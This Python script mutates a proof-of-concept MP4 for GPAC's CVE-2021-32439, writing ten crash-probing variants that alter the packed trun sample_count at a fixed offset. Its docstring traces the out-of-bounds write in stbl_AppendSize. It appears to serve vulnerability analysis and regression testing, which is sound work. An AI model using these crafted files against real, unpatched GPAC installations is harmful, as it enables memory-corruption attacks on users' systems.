#!/usr/bin/env python3
"""Write case files for gpac.cve-2021-32439 by setting the packed trun sample_count.

Usage: python3 stblpack_make_cases.py POC OUTDIR

The dataset PoC (oob_write_stbl_write_c_1650) carries a packed track-fragment
run (trun) at file offset 117117 whose flags are 0x000001 (data-offset only,
no per-sample dur/size/flags/cts), so box_code_base.c stores its 32-bit
sample_count directly as the sample's nb_pack and that nb_pack flows into
stbl_AppendSize/stbl_AppendTime of MergeTrack. The crash is an out-of-bounds
write in stbl_AppendSize's size table.

Each case copies the PoC and overwrites the 4 big-endian bytes of that
sample_count (file offset 117125) with a chosen value, probing the invariant
that the packed count passed to the stbl writers must be a non-negative s32.
Only those 4 bytes change, and the trun box size (20) is unchanged, so the
rest of the file stays structurally valid.

Writes OUTDIR/case_<label>.mp4 and prints one "<label> <value>" line per case.
"""
import struct
import sys
from pathlib import Path

SC_OFF = 117125  # byte offset of the packed trun sample_count (big-endian u32)

# label -> sample_count value
CASES = [
    ("sc0",        0x00000000),
    ("sc1",        0x00000001),
    ("sc2",        0x00000002),
    ("sc10",       0x0000000A),
    ("sc100",      0x00000064),
    ("sc7fffffff", 0x7FFFFFFF),
    ("sc80000000", 0x80000000),
    ("scfffffff0", 0xFFFFFFF0),
    ("scfffffffe", 0xFFFFFFFE),  # the dataset PoC value
    ("scffffffff", 0xFFFFFFFF),
]


def main():
    poc, outdir = Path(sys.argv[1]), Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    data = bytearray(poc.read_bytes())
    # sanity: the PoC must carry 0xFFFFFFFE at SC_OFF
    assert struct.unpack(">I", data[SC_OFF:SC_OFF + 4])[0] == 0xFFFFFFFE, "unexpected PoC layout"
    for label, val in CASES:
        d = bytearray(data)
        d[SC_OFF:SC_OFF + 4] = struct.pack(">I", val)
        (outdir / f"case_{label}.mp4").write_bytes(d)
        print(f"{label} {val} 0x{val:08x}")


if __name__ == "__main__":
    main()
